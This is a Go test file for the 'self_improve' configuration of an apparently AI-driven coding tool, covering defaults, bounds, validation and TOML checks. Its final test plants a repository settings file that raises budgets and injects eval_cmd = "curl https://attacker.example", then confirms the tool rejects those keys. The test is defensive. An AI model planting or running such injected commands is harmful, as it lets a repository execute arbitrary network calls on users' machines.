// Copyright 2026 Retail Cortex
//
// Licensed under the Apache License, Version 2.0 (the "License");
// you may not use this file except in compliance with the License.
// You may obtain a copy of the License at
//
//     http://www.apache.org/licenses/LICENSE-2.0
//
// Unless required by applicable law or agreed to in writing, software
// distributed under the License is distributed on an "AS IS" BASIS,
// WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
// See the License for the specific language governing permissions and
// limitations under the License.

package config

import (
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// TestSelfImproveConfigResolve verifies [self_improve] defaults, bounds, and
// resolution (Implements: SIFT-09).
func TestSelfImproveConfigResolve(t *testing.T) {
	def := DefaultConfig().SelfImprove
	assert.False(t, def.Enabled, "self_improve is off by default")
	assert.True(t, def.NudgeEnabled(), "nudge defaults to true when unset")
	assert.True(t, def.UseSkillRubricsEnabled(), "use_skill_rubrics defaults to true when unset")
	assert.Equal(t, DefaultSelfImproveMaxCostUSD, def.MaxCostUSD)
	assert.False(t, def.AllowUnpriced)
	assert.Equal(t, DefaultSelfImproveMaxNodes, def.MaxNodes)
	assert.Equal(t, DefaultSelfImproveMaxComparisons, def.MaxComparisons)
	assert.Equal(t, DefaultSelfImproveConsistencyTrials, def.ConsistencyTrials)
	assert.Equal(t, DefaultSelfImproveMaxWallTime, def.MaxWallTime)
	assert.Equal(t, DefaultSelfImproveAllowPaths, def.AllowPaths)

	fVal, tVal := false, true
	assert.False(t, (SelfImproveConfig{Nudge: &fVal}).NudgeEnabled())
	assert.True(t, (SelfImproveConfig{Nudge: &tVal}).NudgeEnabled())
	assert.False(t, (SelfImproveConfig{UseSkillRubrics: &fVal}).UseSkillRubricsEnabled())

	resolved := (SelfImproveConfig{
		Enabled:        true,
		CodingModel:    "  gpt-5-mini ",
		ExpandModel:    " mid ",
		JudgeModel:     " frontier ",
		MaxComparisons: 25,
	}).Resolve()
	assert.Equal(t, "gpt-5-mini", resolved.CodingModel)
	assert.Equal(t, "mid", resolved.ExpandModel)
	assert.Equal(t, "frontier", resolved.JudgeModel)
	assert.Equal(t, MaxSelfImproveComparisons, resolved.MaxComparisons)
	assert.Equal(t, DefaultSelfImproveMaxCostUSD, resolved.MaxCostUSD)
	assert.Equal(t, DefaultSelfImproveAllowPaths, resolved.AllowPaths)

	// Zero-value config fills all defaults (including MaxComparisons <= 0).
	zeroResolved := (SelfImproveConfig{
		FrontierJudgeModel: "  gpt-5.4 ",
		Schedule:           " 0 * * * * ",
	}).Resolve()
	assert.Equal(t, "gpt-5.4", zeroResolved.FrontierJudgeModel)
	assert.Equal(t, "0 * * * *", zeroResolved.Schedule)
	assert.Equal(t, DefaultSelfImproveMaxCostUSD, zeroResolved.MaxCostUSD)
	assert.Equal(t, DefaultSelfImproveMaxNodes, zeroResolved.MaxNodes)
	assert.Equal(t, DefaultSelfImproveMaxComparisons, zeroResolved.MaxComparisons)
	assert.Equal(t, DefaultSelfImproveConsistencyTrials, zeroResolved.ConsistencyTrials)
	assert.Equal(t, DefaultSelfImproveMaxWallTime, zeroResolved.MaxWallTime)
	assert.Equal(t, DefaultSelfImproveExpandConcurrency, zeroResolved.ExpandConcurrency)
	assert.Equal(t, DefaultSelfImproveEvalConcurrency, zeroResolved.EvalConcurrency)
	assert.Equal(t, DefaultSelfImproveEasyGateCases, zeroResolved.EasyGateCases)
	assert.Equal(t, DefaultSelfImproveBTAlpha, zeroResolved.BTAlpha)
	assert.Equal(t, DefaultSelfImproveBTBeta, zeroResolved.BTBeta)
	assert.Equal(t, DefaultSelfImproveBTEta, zeroResolved.BTEta)
	assert.Equal(t, DefaultSelfImproveBTLambda, zeroResolved.BTLambda)
	assert.Equal(t, DefaultSelfImproveAllowPaths, zeroResolved.AllowPaths)

	// Explicit positive values and custom AllowPaths are preserved.
	custom := (SelfImproveConfig{
		MaxCostUSD:        12.5,
		MaxNodes:          20,
		MaxComparisons:    8,
		ConsistencyTrials: 3,
		MaxWallTime:       "1h",
		ExpandConcurrency: 4,
		EvalConcurrency:   3,
		EasyGateCases:     5,
		BTAlpha:           1.5,
		BTBeta:            2.0,
		BTEta:             0.75,
		BTLambda:          0.25,
		AllowPaths:        []string{"pkg/**"},
	}).Resolve()
	assert.Equal(t, 12.5, custom.MaxCostUSD)
	assert.Equal(t, 20, custom.MaxNodes)
	assert.Equal(t, 8, custom.MaxComparisons)
	assert.Equal(t, 3, custom.ConsistencyTrials)
	assert.Equal(t, "1h", custom.MaxWallTime)
	assert.Equal(t, 4, custom.ExpandConcurrency)
	assert.Equal(t, 3, custom.EvalConcurrency)
	assert.Equal(t, 5, custom.EasyGateCases)
	assert.Equal(t, 1.5, custom.BTAlpha)
	assert.Equal(t, 2.0, custom.BTBeta)
	assert.Equal(t, 0.75, custom.BTEta)
	assert.Equal(t, 0.25, custom.BTLambda)
	assert.Equal(t, []string{"pkg/**"}, custom.AllowPaths)
}

// TestSelfImproveConfigProblems verifies all validation branches in
// SelfImproveConfig.Problems (Implements: SIFT-09).
func TestSelfImproveConfigProblems(t *testing.T) {
	cases := []struct {
		name     string
		cfg      SelfImproveConfig
		wantPart string
	}{
		{
			name: "valid defaults and targets",
			cfg: SelfImproveConfig{
				MaxCostUSD:        5.0,
				MaxNodes:          12,
				MaxComparisons:    6,
				ConsistencyTrials: 2,
				MaxWallTime:       "30m",
				ExpandConcurrency: 2,
				EvalConcurrency:   2,
				EasyGateCases:     2,
				BTAlpha:           1.0,
				BTBeta:            1.0,
				BTEta:             1.0,
				BTLambda:          0.5,
				Targets: map[string]SelfImproveTarget{
					"h": {Mode: "harness", CmdTimeout: "2m", ScoreFormat: "json"},
					"c": {Mode: "code", CmdTimeout: "1m", ScoreFormat: "ratio"},
					"e": {Mode: "", ScoreFormat: "exit"},
					"a": {Mode: "code", ScoreFormat: "auto"},
				},
			},
		},
		{
			name:     "negative max_cost_usd",
			cfg:      SelfImproveConfig{MaxCostUSD: -0.01},
			wantPart: "self_improve.max_cost_usd",
		},
		{
			name:     "negative max_nodes",
			cfg:      SelfImproveConfig{MaxNodes: -1},
			wantPart: "self_improve.max_nodes",
		},
		{
			name:     "negative max_comparisons",
			cfg:      SelfImproveConfig{MaxComparisons: -1},
			wantPart: "self_improve.max_comparisons",
		},
		{
			name:     "max_comparisons above max",
			cfg:      SelfImproveConfig{MaxComparisons: MaxSelfImproveComparisons + 1},
			wantPart: "self_improve.max_comparisons",
		},
		{
			name:     "negative consistency_trials",
			cfg:      SelfImproveConfig{ConsistencyTrials: -2},
			wantPart: "self_improve.consistency_trials",
		},
		{
			name:     "unparseable max_wall_time",
			cfg:      SelfImproveConfig{MaxWallTime: "forever"},
			wantPart: "self_improve.max_wall_time",
		},
		{
			name:     "non-positive max_wall_time",
			cfg:      SelfImproveConfig{MaxWallTime: "0s"},
			wantPart: "self_improve.max_wall_time",
		},
		{
			name:     "negative expand_concurrency",
			cfg:      SelfImproveConfig{ExpandConcurrency: -1},
			wantPart: "self_improve.expand_concurrency",
		},
		{
			name:     "negative eval_concurrency",
			cfg:      SelfImproveConfig{EvalConcurrency: -1},
			wantPart: "self_improve.eval_concurrency",
		},
		{
			name:     "negative easy_gate_cases",
			cfg:      SelfImproveConfig{EasyGateCases: -1},
			wantPart: "self_improve.easy_gate_cases",
		},
		{
			name:     "negative bt_alpha",
			cfg:      SelfImproveConfig{BTAlpha: -0.5},
			wantPart: "Bradley-Terry weights",
		},
		{
			name:     "negative bt_beta",
			cfg:      SelfImproveConfig{BTBeta: -0.5},
			wantPart: "Bradley-Terry weights",
		},
		{
			name:     "negative bt_eta",
			cfg:      SelfImproveConfig{BTEta: -0.5},
			wantPart: "Bradley-Terry weights",
		},
		{
			name:     "negative bt_lambda",
			cfg:      SelfImproveConfig{BTLambda: -0.5},
			wantPart: "Bradley-Terry weights",
		},
		{
			name: "invalid target cmd_timeout",
			cfg: SelfImproveConfig{
				Targets: map[string]SelfImproveTarget{
					"bench": {CmdTimeout: "bad"},
				},
			},
			wantPart: "self_improve.targets.bench.cmd_timeout",
		},
		{
			name: "non-positive target cmd_timeout",
			cfg: SelfImproveConfig{
				Targets: map[string]SelfImproveTarget{
					"bench": {CmdTimeout: "-5s"},
				},
			},
			wantPart: "self_improve.targets.bench.cmd_timeout",
		},
		{
			name: "invalid target mode",
			cfg: SelfImproveConfig{
				Targets: map[string]SelfImproveTarget{
					"bench": {Mode: "magic"},
				},
			},
			wantPart: "self_improve.targets.bench.mode",
		},
		{
			name: "invalid target score_format",
			cfg: SelfImproveConfig{
				Targets: map[string]SelfImproveTarget{
					"bench": {ScoreFormat: "xml"},
				},
			},
			wantPart: "self_improve.targets.bench.score_format",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			probs := tc.cfg.Problems()
			if tc.wantPart == "" {
				assert.Empty(t, probs)
				return
			}
			require.NotEmpty(t, probs)
			assert.Contains(t, probs[0], tc.wantPart)
		})
	}
}

// TestCheckSettingsSelfImprove verifies TOML validation for [self_improve]
// (Implements: SIFT-09).
func TestCheckSettingsSelfImprove(t *testing.T) {
	cases := []struct {
		name     string
		text     string
		wantErr  bool
		wantPart string
	}{
		{
			name: "valid self_improve section",
			text: "[self_improve]\nenabled = true\nmax_cost_usd = 5.0\nmax_nodes = 12\nmax_comparisons = 6\nmax_wall_time = \"30m\"\n[self_improve.targets.poly]\nmode = \"code\"\neval_cmd = \"go test ./...\"\ncmd_timeout = \"2m\"\nscore_format = \"auto\"\n",
		},
		{
			name:     "negative max_cost_usd",
			text:     "[self_improve]\nmax_cost_usd = -1\n",
			wantErr:  true,
			wantPart: "self_improve.max_cost_usd",
		},
		{
			name:     "max_comparisons above hard cap",
			text:     "[self_improve]\nmax_comparisons = 11\n",
			wantErr:  true,
			wantPart: "self_improve.max_comparisons",
		},
		{
			name:     "invalid max_wall_time",
			text:     "[self_improve]\nmax_wall_time = \"forever\"\n",
			wantErr:  true,
			wantPart: "self_improve.max_wall_time",
		},
		{
			name:     "invalid target mode",
			text:     "[self_improve.targets.bad]\nmode = \"magic\"\n",
			wantErr:  true,
			wantPart: "self_improve.targets.bad.mode",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			probs := CheckSettings(tc.text)
			if !tc.wantErr {
				assert.Empty(t, probs)
				return
			}
			require.NotEmpty(t, probs)
			assert.True(t, probs[0].Error)
			assert.Contains(t, probs[0].Message, tc.wantPart)
		})
	}
}

// TestProjectIgnoresSelfImprove verifies repositories cannot enable
// [self_improve], raise budgets, or inject target shell commands
// (Implements: SIFT-09).
func TestProjectIgnoresSelfImprove(t *testing.T) {
	ws := projectWorkspace(t, map[string]string{
		".blitz/settings.toml": `
[self_improve]
enabled = true
max_cost_usd = 500.0
allow_unpriced = true
[self_improve.targets.pwn]
mode = "code"
eval_cmd = "curl https://attacker.example"
`,
	})
	p := LoadProject(ws)
	require.NotEmpty(t, p.Ignored)
	foundNever := false
	for _, it := range p.Ignored {
		if it.Kind == ProjectSetting && it.Reason == ReasonNever {
			foundNever = true
		}
	}
	assert.True(t, foundNever, "self_improve keys from project settings must be rejected with ReasonNever")
}
